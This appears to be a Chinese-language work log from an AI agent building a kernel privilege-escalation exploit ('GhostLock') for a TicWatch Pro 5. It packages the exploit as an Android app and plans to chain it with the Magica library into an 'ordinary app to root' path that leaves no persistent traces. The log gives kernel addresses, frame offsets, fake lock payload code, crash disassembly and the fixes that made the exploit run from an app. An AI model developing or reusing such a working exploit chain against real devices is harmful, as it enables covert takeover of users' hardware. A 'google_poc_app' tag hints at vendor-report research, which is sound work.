# 第 24 轮：把 GhostLock PoC 打包成 Android App + Magica 作为 W2/W3

日期：2026-09-29 01:0x
设备：TicWatch Pro 5（`dace` / SW5100），`5.15.144-android13-8-gc8ae98590581-ab151`，Android 13，**user 版**

---

## 一、结论速览

| 目标 | 结果 |
|---|---|
| 用 `android create` 建 Android 项目并包装 PoC | ✅ **完成**，APK 已装到设备并可跑完整链路 |
| 查清 Magica 能否作为 W2/W3（内存级 root） | ✅ **机制完全查清**，且与 W1 天然咬合；有一个未验证风险 |
| App 语境下 W1 拿到 permissive | ❌ **未拿到**，但已定位到**系统性**（非随机）失败点 |

---

## 二、本轮最重要的环境发现：设备是 32 位用户态

```
ro.zygote              = zygote32
ro.product.cpu.abilist = armeabi-v7a,armeabi
ro.build.type = user    ro.debuggable = 0    ro.secure = 1
所有 App 进程 Seccomp = 2（filter 已启用）
```

内核是 arm64，所以 64 位 ELF 仍然能跑 —— 这正是 `gl_dace42` 从 adb shell 可用的原因。
但 **PoC 绝对不能改成 32 位编译**，两个硬理由：

1. 载荷里全是 64 位内核虚拟地址（`0xffffff8002d240f8`、`0xffffff80690d0e80`…），
   armeabi-v7a 下 `uintptr_t` 只有 32 位，**装不下**。
2. `off = 0x60`、`Ein = 0x1F0`、`rt_waiter @ sp+0x98`、`greqs @ sp+0x18` 全部是按
   **64 位 syscall 入口**（`el0t_64_sync` → `__arm64_sys_*`）量出来的。32 位调用者走
   `el0t_32_sync` → `__arm64_compat_sys_*`，帧大小不同，几何整体漂移。

> 若将来真要纯 32 位化，需要重新量 compat 帧。推导式：
> `off_compat = 0xF0 + F(compat_sys_setsockopt) − F(compat_sys_futex)`
> （两个 syscall 都由同一线程发出，入口开销 `E` 相消，只有那两个 wrapper 帧不同。）

**采用的架构**：App 只做 32 位 JNI 垫片，用 `posix_spawn` **exec 一个原样不动的 64 位 runner**。

```
untrusted_app (32-bit, uid 10089)
   └─ libghostlock.so        32 位 JNI 垫片
        └─ posix_spawn()
             └─ libghostlock64.so    真正的 PoC，64 位静态 PIE
```

`libghostlock64.so` 塞进 `jniLibs/{arm64-v8a,armeabi-v7a}/` 只为让 PackageManager 解包
（配 `packaging.jniLibs.useLegacyPackaging = true`）。
垫片给它一根 pipe，把 stdout 每行转发到 logcat（tag `google_poc_app`），诊断零丢失。

**已实测：`untrusted_app` 在 SELinux enforcing 下可以 exec `nativeLibraryDir` 里的文件。**

---

## 三、App 语境的两个非显然前置条件（都是本轮踩出来的）

### 1. 必须声明 `INTERNET` 权限 —— 否则 exploit 根本不启动

mcast route 要 `socket(AF_INET, SOCK_DGRAM|SOCK_CLOEXEC, 0)`（`fops.c:412`）才能做
`setsockopt(IPPROTO_IP, MCAST_BLOCK_SOURCE, …)`。App 域缺此权限 → **errno=1 (EPERM)**。

```
[-] mcast route socket errno=1     ← 最初 9 次 attempt 全部无效的根因
```

### 2. 必须挂前台服务 —— 否则 lmkd 中途 SIGKILL

堆喷持 ~1000 个 order-2（16 KiB）块 + 416 个 queued frag page。后台 App 优先级低：

```
runner exited rc=-2009        ← WIFSIGNALED, WTERMSIG = 9
```

加 `ExploitService`（前台服务）后不再出现。

---

## 四、App 语境下的实测进展（好消息：几何是对的）

`--dry-run` 一次通过；`--w1-only` 完整跑通到 PI walk：

```
[*] main requeue ret=-1 errno=35 (EDEADLK as upstream expects)   ← 上游要求的死锁回滚条件命中
[*] waiter futex done tid=8600 ret=-1 errno=11 sigusr1=1
[*] mcast route enter ... off=96 attempts=8 probe=0              ← 与 adb 成功轮完全一致的几何
```

两次运行的 panic 现场给出**决定性证据**：

```
CPU: 1 PID: 8602 Comm: libghostlock64.
pc : rt_mutex_adjust_prio_chain+0x4b8/0x14c0
x27: ffffff8032f7ce80      ← 与该轮日志 lock=ffffff8032f7ce80 完全一致！
x0 : 0000007fd232af87      ← 用户态地址
fault = 0x0000007fd232afbf = x0 + 0x38
```

`x27 = waiter->lock` 正是我们 stamp 进去的 `fake_lock` ⇒
**`off = 0x60` 的盖章在 App 语境下确实命中了 `waiter->lock`**（第一次拿到 App 侧的直接证据）。

---

## 五、失败点已精确定位（系统性，不是随机）

两次 panic **签名完全一致**（只有每轮地址不同），说明是 App 语境下的确定性分支，可修：

| | 运行 1 | 运行 2 |
|---|---|---|
| pc | `rt_mutex_adjust_prio_chain+0x4b8` | `rt_mutex_adjust_prio_chain+0x4b8` |
| fault | `0x7fe82b0fbf` = x0+0x38 | `0x7fd232afbf` = x0+0x38 |
| x27 | `ffffff80690d0e80` = fake_lock ✓ | `ffffff8032f7ce80` = fake_lock ✓ |
| x20 | 1 | 1 |

反汇编 `rt_mutex_adjust_prio_chain`（本地 `fw/vmlinux.elf`）得到崩溃现场：

```
+0x490  cmp  x27, x13                  ; waiter->lock vs orig_lock
+0x49c  ldar x8, [x27,#0x18]           ; lock->owner
+0x4a4  cmp  x8, x5
+0x4ac  tbz  w20, #0, +0x4cc           ; w20=1 → 不跳，进入 deadlock 检测
+0x4b0  ldr  x0, [x27, #0x10]          ; x0 = lock->waiters.rb_leftmost
+0x4b4  cbz  x0, +0x4c28
+0x4b8  ldr  x8, [x0, #0x38]           ; ★ PANIC：把 rb_leftmost 当 waiter 读 ->lock
```

即 **`fake_lock->waiters.rb_leftmost`（偏移 `+0x10`）读出来是用户态地址**。

而我们构造时是明确写了的（`util.c:906-915`）：

```c
put32(p, LOCK_OFF + 0x00, 0);            /* wait_lock        */
put64(p, LOCK_OFF + 0x08, fake_w0);      /* waiters.rb_root  */
put64(p, LOCK_OFF + 0x10, fake_w0);      /* waiters.rb_leftmost  ← 期望值 */
put64(p, LOCK_OFF + 0x18, waiter_task);  /* owner（必须是真 task_struct）*/
```

所以待查的是：**为什么 `payload_base + LOCK_OFF + 0x10` 处的内容不是我们写的 `fake_w0`**。
候选原因（按可验证性排序）：

1. **`payload_base` 对应的物理页不是我们 skb frag 数据落到的那一页** ——
   即 App 语境下 `mm_struct` 泄漏/伪造映射（`kernelsnitch`）落到了别处。
   注意日志里 `prepare_kernel_page ok attempt=1` 的自检是通过的，说明伪造映射本身能读回我们的字节，
   但自检只验了 `selinux_state.initialized` 那一个字节，未验 `LOCK_OFF+0x10`。
2. 页面在喷完后被回收重用（App 语境内存压力更大）。
3. `x27` 虽等于 fake_lock，但 `waiter` 本身不是我们 stamp 的那个（同一地址第二轮复用）。

**建议的下一步（成本最低、信息量最大）**：在 `do_multicast_fake_lock_route` 进入前，
通过伪造映射把 `payload_base + LOCK_OFF + 0x00..+0x20` 和 `W0_OFF + 0x00..+0x10`
**读回来打日志**，与期望值逐字比对。这一步不需要再崩设备。

---

## 六、Magica（Howard20181/Magica，作者 vvb2060）—— 把 permissive 兑换成 root

机制（`libmagica/src/main/jni/magica.cpp`，已完整通读）：

1. App 声明 `android:zygotePreloadName` → Android 为它 fork 一个**每 App zygote**；
   `AppZygote.doPreload()` 在那里加载 `libmagica.so` —— 此时尚未 specialize，**能力集完整**。
2. `JNI_OnLoad` 用 **LSPlt** 把 `libandroid_runtime.so` 的 `capset` **PLT hook 成空函数**，
   于是 zygote 派生隔离进程时的**降权动作失效**。
3. `MagicaRoot.root()`：把 `CAP_SETUID / CAP_SETGID / CAP_SETPCAP` 提到
   effective+permitted+inheritable，然后 `setresuid(0,0,0)`、`setresgid`、`setgroups`。

**纯内存**：不动 `/system`、不写 `persist`、不解锁 bootloader。
唯一前置条件是 **SELinux permissive**（`MagicaRoot` 的 javadoc 明写）。

⇒ **W1（拿到 permissive）+ Magica 正好串成"普通 App → root"全链，且无持久化痕迹。** 这就是你要的 W2/W3。

已把 `libmagica` 作为 `:libmagica` 模块 vendor 进项目（含 LSPlt 子模块，
`elf_util.cc` 有 `__arm__` 分支，可编 32 位），并在 manifest 里接好
`zygotePreloadName` + `isolatedProcess/useAppZygote` 的 `RootService`。

**未验证风险**：上游 README 明说需要 **seccomp 被禁用**，而本设备所有 App 进程
`Seccomp: 2`（`SECCOMP_MODE_FILTER`）。`magica.cpp` 装了 `SIGSYS` handler 兜底
（"setresuid fail"），是否够用在 user 版 + seccomp 开启的设备上，**尚未实测**。

---

## 七、产物

- `work/GhostLockApp/` —— Gradle 项目（AGP 9.0.1 / Gradle 9.1.0 / Compose）
  - `app/src/main/cpp/jni_bridge.c` 32 位垫片（posix_spawn + logcat 泵）
  - `app/src/main/java/io/github/ghostlock/dace/`：`MainActivity` / `ExploitService` /
    `NativeBridge` / `AppZygote` / `RootService`
  - `libmagica/` —— vendor 的 Magica + LSPlt
  - `README.md` —— 完整设计说明与坑位清单
- `work/build_runner.sh` —— 重建 64 位 runner 并放进 `jniLibs/`
- `work/gl_app.sh` —— install / run / log 辅助脚本
- 取证：`work/pstore/dmesg-ramoops-1.app1.txt`、`dmesg-ramoops-1.app2.txt`、`work/w1_app_3.log`

## 八、环境坑位（都已踩过，别再踩）

- `./gradlew` 在 MSYS2 下报 `ClassNotFoundException: GradleWrapperMain`（classpath 转换）
  ⇒ 直接用缓存的 `~/.gradle/wrapper/dists/gradle-9.1.0-bin/*/gradle-9.1.0/bin/gradle`，
  并设 `JAVA_HOME` 指向 JDK 21。
- **`local.properties` 必须用正斜杠**：Java `Properties` 把 `\` 当转义，
  `sdk.dir=C:\Users\...` 会静默变成 `C:Users...`，AGP 报
  `文件名、目录名或卷标语法不正确`（`SdkLocator.validateSdkPath`）。
- AGP 9 不接受 manifest 里的 `android:extractNativeLibs`，改写到
  `packaging { jniLibs { useLegacyPackaging = true } }`。
- `android create` 只支持 `--name=` / `-o=` / `--minSdk=`（**不支持** `--applicationId`）。
- NDK `-static` 时 `liblog.a` 不存在 ⇒ runner 保持 printf-to-stdout，由垫片转发 logcat。
- 用 bash 算 64 位内核地址会溢出成负数（bash 是 signed 64-bit）⇒ 用 Python 算。
